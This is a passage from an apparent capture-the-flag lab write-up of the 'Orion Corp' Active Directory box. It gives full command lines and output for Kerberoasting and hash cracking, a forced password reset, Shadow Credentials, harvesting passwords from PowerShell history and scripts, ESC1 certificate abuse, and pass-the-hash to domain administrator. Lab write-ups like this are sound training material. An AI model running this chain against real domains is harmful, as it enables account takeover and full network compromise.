WINRM       10.0.0.6        5985   WS-IT            [*] Windows 11 / Server 2025 Build 26100 (name:WS-IT) (domain:orion.local)
WINRM       10.0.0.5        5985   DC01             [-] orion.local\b.williams:REDACTED
WINRM       10.0.0.6        5985   WS-IT            [-] orion.local\b.williams:REDACTED
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

### LDAP User Enumeration

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc ldap 10.0.0.5 -u 'b.williams' -p 'REDACTED' --users-export users.txt
LDAP        10.0.0.5        389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:orion.local) (signing:Enforced) (channel binding:When Supported)
LDAP        10.0.0.5        389    DC01             [+] orion.local\b.williams:REDACTED
LDAP        10.0.0.5        389    DC01             [*] Enumerated 12 domain users: orion.local
LDAP        10.0.0.5        389    DC01             -Username-                    -Last PW Set-       -BadPW-  -Description-
LDAP        10.0.0.5        389    DC01             Administrator                 2026-10-05 17:39:12 0        Built-in account for administering the computer/domain
LDAP        10.0.0.5        389    DC01             Guest                         <never>             0        Built-in account for guest access to the computer/domain
LDAP        10.0.0.5        389    DC01             krbtgt                        2026-10-03 15:11:12 0        Key Distribution Center Service Account
LDAP        10.0.0.5        389    DC01             b.williams                    2026-10-03 16:11:15 0
LDAP        10.0.0.5        389    DC01             j.carter                      2026-10-03 15:21:45 0
LDAP        10.0.0.5        389    DC01             s.mitchell                    2026-10-03 17:51:43 0
LDAP        10.0.0.5        389    DC01             d.brooks                      2026-10-03 15:21:45 0
LDAP        10.0.0.5        389    DC01             m.reeves                      2026-10-03 16:01:04 0
LDAP        10.0.0.5        389    DC01             svc-pki                       2026-10-03 15:33:55 0
LDAP        10.0.0.5        389    DC01             m.white                       2026-10-03 17:49:48 0
LDAP        10.0.0.5        389    DC01             svc-onboarding                2026-10-06 19:30:28 0        HR onboarding automation - creates and resets staff accounts
LDAP        10.0.0.5        389    DC01             d.miller                      2026-10-03 18:00:55 0
LDAP        10.0.0.5        389    DC01             [*] Writing 12 local users to users.txt
```

The `svc-onboarding` account stood out because its description suggests an automation role.

### AS-REP Roasting

AS-REP roasting was unsuccessful.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ impacket-GetNPUsers orion.local/:@10.0.0.5 -usersfile users.txt -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User b.williams doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User j.carter doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User s.mitchell doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User d.brooks doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User m.reeves doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User svc-pki doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User m.white doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User svc-onboarding doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User d.miller doesn't have UF_DONT_REQUIRE_PREAUTH set
```

### Kerberoasting

I then tested for Kerberoasting.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc ldap 10.0.0.5 -u 'b.williams' -p 'REDACTED' --kerberoasting krb_hashes.txt
LDAP        10.0.0.5        389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:orion.local) (signing:Enforced) (channel binding:When Supported)
LDAP        10.0.0.5        389    DC01             [+] orion.local\b.williams:REDACTED
LDAP        10.0.0.5        389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.0.0.5        389    DC01             [*] Total of records returned 1
LDAP        10.0.0.5        389    DC01             [*] sAMAccountName: svc-onboarding, memberOf: CN=Helpdesk Operators,OU=Orion,DC=orion,DC=local, pwdLastSet: 2026-10-06 19:30:28.048542, lastLogon: <never>
LDAP        10.0.0.5        389    DC01             $krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local\svc-onboarding*$9036badd056c34a9bb0717822816cd0d$[REDACTED]
```

We got the svc-onboarding hash.

I attempted to crack the TGS hash offline.

```zsh
hashcat '$krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local\svc-onboarding*$9036badd056c34a9bb0717822816cd0d$[REDACTED]' Security/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

Successfully initialized the NVIDIA main driver CUDA runtime library.

Failed to initialize NVIDIA RTC library.

* Device #1: CUDA SDK Toolkit not installed or incorrectly installed.
             CUDA SDK Toolkit required for proper device support and utilization.
             For more information, see: https://hashcat.net/faq/wrongdriver
             Falling back to OpenCL runtime.

nvmlDeviceGetFanSpeed(): Not Supported

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #01: NVIDIA GeForce RTX 3060 Laptop GPU, 5806/5806 MB (1451 MB allocatable), 30MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 775 MB (6653 MB free)

Dictionary cache hit:
* Filename..: Security/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local\svc-onboarding*$9036badd056c34a9bb0717822816cd0d$[REDACTED]:[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local...2d8bfd
Time.Started.....: Sat Dec  5 15:19:09 2026 (0 secs)
Time.Estimated...: Sat Dec  5 15:19:09 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (Security/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 29937.7 kH/s (7.84ms) @ Accel:1024 Loops:1 Thr:32 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 1966080/14344385 (13.71%)
Rejected.........: 0/1966080 (0.00%)
Restore.Point....: 983040/14344385 (6.85%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: computer? -> bragg5
Hardware.Mon.#01.: Temp: 34c Util:  3% Core:1425MHz Mem:7001MHz Bus:8

Started: Sat Dec  5 15:19:09 2026
Stopped: Sat Dec  5 15:19:10 2026
```

The hash was successfully cracked.

## Active Directory Privilege Escalation

### BloodHound Collection and ACL Analysis

I also collected Active Directory data with RustHound-CE for BloodHound analysis.

![bloodhound-1](/assets/img/posts/orioncorp/bh1.png)

`svc-onboarding` belongs to `HELPDESKOPS`, which has `ForceChangePassword` rights over three users.

I focused on `S.MITCHELL`, which has outbound object-control rights, including `GenericWrite` over `M.WHITE` and `D.MILLER`.

![bloodhound-1](/assets/img/posts/orioncorp/bh2.png)

`M.WHITE` was the next target because it belongs to `WS-IT-REMOTEACCESS`.

![bloodhound-1](/assets/img/posts/orioncorp/bh3.png)

The resulting attack path is:

svc-onboarding --> ForceChangePassword --> S.MITCHELL --> genericwrite (shadowCreds or kerberoast) --> M.WHITE --> winrm to IT Workstation

I used the `ForceChangePassword` permission to reset `S.MITCHELL`'s password.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ bloodyAD --host DC01.orion.local -i 10.0.0.5 -u svc-onboarding -p 'REDACTED' -d orion.local set password S.MITCHELL REDACTED
2026-12-05T14:35:58.275064Z  INFO Connected to DC01.orion.local (domain: orion.local)
Password changed successfully!
```

### Shadow Credentials on M.WHITE

Next, I tested Shadow Credentials against `M.WHITE`.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ certipy shadow auto -u 's.mitchell' -p 'REDACTED' -account 'm.white' -dc-ip DC01.orion.local -ns 10.0.0.5
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'm.white'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '624dfaf2d4b543e7a83c34d738e700f7'
[*] Adding Key Credential with device ID '624dfaf2d4b543e7a83c34d738e700f7' to the Key Credentials for 'm.white'
[*] Successfully added Key Credential with device ID '624dfaf2d4b543e7a83c34d738e700f7' to the Key Credentials for 'm.white'
[*] Authenticating as 'm.white' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'm.white@orion.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'm.white.ccache'
File 'm.white.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote credential cache to 'm.white.ccache'
[*] Trying to retrieve NT hash for 'm.white'
[*] Restoring the old Key Credentials for 'm.white'
[*] Successfully restored the old Key Credentials for 'm.white'
[*] NT hash for 'm.white': [REDACTED]
```

### Remote Access to the IT Workstation

The recovered account was able to authenticate to the IT workstation over WinRM.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ evil-winrm-py -i 10.0.0.6 -u 'm.white' -H 'REDACTED'
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to '10.0.0.6:5985' as 'm.white'
evil-winrm-py PS C:\Users\m.white\Documents>
```

I checked the account's groups, privileges, and accessible files.

```zsh
evil-winrm-py PS C:\Users\m.white\Documents> whoami /all

USER INFORMATION
----------------

User Name     SID
============= =============================================
orion\m.white S-1-5-21-285037524-3800758587-3641439792-1111


GROUP INFORMATION
-----------------

Group Name                             Type             SID                                           Attributes
====================================== ================ ============================================= ==================================================
Everyone                               Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
ORION\WS-IT-RemoteAccess               Group            S-1-5-21-285037524-3800758587-3641439792-1110 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
evil-winrm-py PS C:\Users\m.white\Documents> cd ..
evil-winrm-py PS C:\Users\m.white> tree /f /a
Folder PATH listing for volume Windows
Volume serial number is 7EC2-1A39
C:.
+---Contacts
+---Desktop
|       user.txt
|
+---Documents
+---Downloads
+---Favorites
|   |   Bing.url
|   |
|   \---Links
+---Links
|       Desktop.lnk
|       Downloads.lnk
|
+---Music
+---Pictures
+---Saved Games
+---Searches
\---Videos
```

The account has no special privileges, but the user flag is there.

I inspected the PowerShell command history.

```zsh
evil-winrm-py PS C:\ProgramData> type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
Get-Process
Get-ChildItem C:\Shares
cd C:\Shares\IT
dir
ipconfig /all
Test-Connection DC01
$cred = New-Object System.Management.Automation.PSCredential('ORION\m.reeves', (ConvertTo-SecureString 'REDACTED' -AsPlainText -Force))
Invoke-Command -ComputerName WS-IT -Credential $cred -ScriptBlock { whoami }
net use Z: \\WS-IT\IT /user:ORION\m.reeves REDACTED
Get-EventLog -LogName System -Newest 10
cls
exit
```

The history contains plaintext credentials for `m.reeves`.

`m.reeves` belongs to `WS-IT-Admins`, making the account a potential route to local administrator access on the workstation.

![bloodhound-1](/assets/img/posts/orioncorp/bh4.png)

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ evil-winrm-py -i 10.0.0.6 -u 'm.reeves' -p 'REDACTED'
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to '10.0.0.6:5985' as 'm.reeves'
evil-winrm-py PS C:\Users\m.reeves\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                           Type             SID                                           Attributes
==================================== ================ ============================================= ===============================================================
Everyone                             Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators               Alias            S-1-5-32-544                                  Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Remote Management Users      Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                 Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
ORION\WS-IT-Admins                   Group            S-1-5-21-285037524-3800758587-3641439792-1112 Mandatory group, Enabled by default, Enabled group
ORION\WS-IT-RemoteAccess             Group            S-1-5-21-285037524-3800758587-3641439792-1110 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Label            S-1-16-12288
```

### Enumerating the IT Share

After further workstation enumeration, I returned to the IT shares that the previous accounts could not access.

```zsh
└─$ nxc smb hosts.txt -u 'M.REEVES' -p 'REDACTED' --shares
SMB         10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB         10.0.0.5        445    DC01             [+] orion.local\M.REEVES:REDACTED
SMB         10.0.0.6        445    WS-IT            [+] orion.local\M.REEVES:REDACTED (Pwn3d!)
SMB         10.0.0.5        445    DC01             [*] Enumerated shares
SMB         10.0.0.5        445    DC01             Share           Permissions            Remark
SMB         10.0.0.5        445    DC01             -----           -----------            ------
SMB         10.0.0.5        445    DC01             ADMIN$                                 Remote Admin
SMB         10.0.0.5        445    DC01             C$                                     Default share
SMB         10.0.0.5        445    DC01             IPC$            READ                   Remote IPC
SMB         10.0.0.5        445    DC01             NETLOGON        READ                   Logon server share
SMB         10.0.0.5        445    DC01             SYSVOL          READ                   Logon server share
SMB         10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB         10.0.0.6        445    WS-IT            Share           Permissions            Remark
SMB         10.0.0.6        445    WS-IT            -----           -----------            ------
SMB         10.0.0.6        445    WS-IT            ADMIN$          READ,WRITE             Remote Admin
SMB         10.0.0.6        445    WS-IT            C$              READ,WRITE             Default share
SMB         10.0.0.6        445    WS-IT            Company         READ,WRITE (ACL)       Company documents - all staff
SMB         10.0.0.6        445    WS-IT            IPC$            READ                   Remote IPC
SMB         10.0.0.6        445    WS-IT            IT              READ,WRITE (ACL)       IT admins only
SMB         10.0.0.6        445    WS-IT            Uploads         READ,WRITE             Public Upload Share
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

The `m.reeves` account has administrative access to the workstation and can read the restricted IT share.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ impacket-smbclient m.reeves:'REDACTED'@10.0.0.6
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# use iT
# ls
drw-rw-rw-          0  Sat Oct  3 19:56:14 2026 .
drw-rw-rw-          0  Sat Oct  3 19:59:18 2026 ..
drw-rw-rw-          0  Sat Oct  3 19:58:07 2026 Docs
drw-rw-rw-          0  Sat Oct  3 20:15:43 2026 Logs
drw-rw-rw-          0  Sat Oct  3 19:55:54 2026 Scripts
drw-rw-rw-          0  Sat Oct  3 19:56:05 2026 Tools
```

With recurrsive get we could grab all the folders content at onece.

### PKI Service Account Credential Discovery

The script `Scripts/Publish-CRL.ps1` contains hardcoded credentials for the PKI service account.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ cat Scripts/Publish-CRL.ps1
<#
.SYNOPSIS
    Scheduled maintenance task for Orion Corp PKI.
    Publishes the latest CRL and verifies CA service health.

.NOTES
    Author:   IT Operations
    Contact:  it-ops@orion.local
    Schedule: Daily 02:00 via Task Scheduler on DC01
    Account:  svc-pki (dedicated PKI service account)
#>

# --- Service account credentials (used to connect to the CA) ---
$caUser = "ORION\svc-pki"
$caPass = ConvertTo-SecureString 'REDACTED' -AsPlainText -Force
$caCred = New-Object System.Management.Automation.PSCredential($caUser, $caPass)

$CAName   = "DC01\orion-DC01-CA"
$CrlPath  = "\\DC01\CRLDist$"
$LogFile  = "C:\Shares\IT\Logs\crl-publish.log"

function Write-Log {
    param([string]$Message)
    $ts = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    Add-Content -Path $LogFile -Value "$ts  $Message"
}

Write-Log "=== CRL publish job started ==="

try {
    # Re-publish the Certificate Revocation List
    Write-Log "Publishing CRL for $CAName ..."
    certutil -config $CAName -CRL | Out-Null
    Write-Log "CRL published successfully."

    # Copy freshly generated CRL to the distribution point
    $src = "C:\Windows\System32\CertSrv\CertEnroll\*.crl"
    Copy-Item -Path $src -Destination $CrlPath -Force
    Write-Log "CRL copied to distribution point $CrlPath."

    # Verify CA service is running
    $svc = Get-Service -Name CertSvc -ErrorAction Stop
    if ($svc.Status -ne 'Running') {
        Write-Log "WARNING: CertSvc not running (status: $($svc.Status)). Attempting restart."
        Start-Service CertSvc
    } else {
        Write-Log "CertSvc healthy (Running)."
    }
}
catch {
    Write-Log "ERROR: $($_.Exception.Message)"
}

Write-Log "=== CRL publish job finished ==="
```

## Active Directory Certificate Services: ESC1

### Certificate Authority and Template Enumeration

I used the recovered service-account credentials to enumerate AD CS and identify vulnerable certificate templates.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ certipy find -u svc-pki -p 'REDACTED' -dc-ip 10.0.0.5 -target DC01.orion.local -vulnerable -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 19 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'orion-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'orion-DC01-CA'
[*] Checking web enrollment for CA 'orion-DC01-CA' @ 'DC01.orion.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : orion-DC01-CA
    DNS Name                            : DC01.orion.local
    Certificate Subject                 : CN=orion-DC01-CA, DC=orion, DC=local
    Certificate Serial Number           : 10CEC7AA2F7D31AD4064CBA0BF227013
    Certificate Validity Start          : 2026-10-03 16:25:15+00:00
    Certificate Validity End            : 2031-10-03 16:35:14+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : ORION.LOCAL\Administrators
      Access Rights
        ManageCa                        : ORION.LOCAL\Administrators
                                          ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        ManageCertificates              : ORION.LOCAL\Administrators
                                          ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Enroll                          : ORION.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : OrionAuth
    Display Name                        : OrionAuth
    Certificate Authorities             : orion-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 5 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2026-10-06T15:42:14+00:00
    Template Last Modified              : 2026-10-06T15:43:10+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : ORION.LOCAL\svc-pki
                                          ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : ORION.LOCAL\Administrator
        Full Control Principals         : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Write Owner Principals          : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Write Dacl Principals           : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Write Property Enroll           : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : ORION.LOCAL\svc-pki
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.

```

### Exploiting ESC1

The `OrionAuth` template is vulnerable to ESC1: it allows the enrollee to supply the subject and supports client authentication, without manager approval.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ certipy req -u svc-pki -p 'REDACTED' -dc-ip 10.0.0.5 -target DC01.orion.local -ca orion-DC01-CA -template OrionAuth -upn 'administrator@orion.local' -sid S-1-5-21-285037524-3800758587-3641439792-500
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 42
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@orion.local'
[*] Certificate object SID is 'S-1-5-21-285037524-3800758587-3641439792-500'
[*] Saving certificate and private key to 'administrator.pfx'
File 'administrator.pfx' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote certificate and private key to 'administrator.pfx'

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ certipy auth -pfx administrator.pfx -dc-ip 10.0.0.5
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@orion.local'
[*]     SAN URL SID: 'S-1-5-21-285037524-3800758587-3641439792-500'
[*]     Security Extension SID: 'S-1-5-21-285037524-3800758587-3641439792-500'
[*] Using principal: 'administrator@orion.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
File 'administrator.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@orion.local': REDACTED:REDACTED
```

### Domain Administrator Access

Pass the hash

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ evil-winrm-py -i 10.0.0.5 -u administrator -H REDACTED
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to '10.0.0.5:5985' as 'administrator'
evil-winrm-py PS C:\Users\Administrator\Documents>
```

And that's it for Orion Corp!
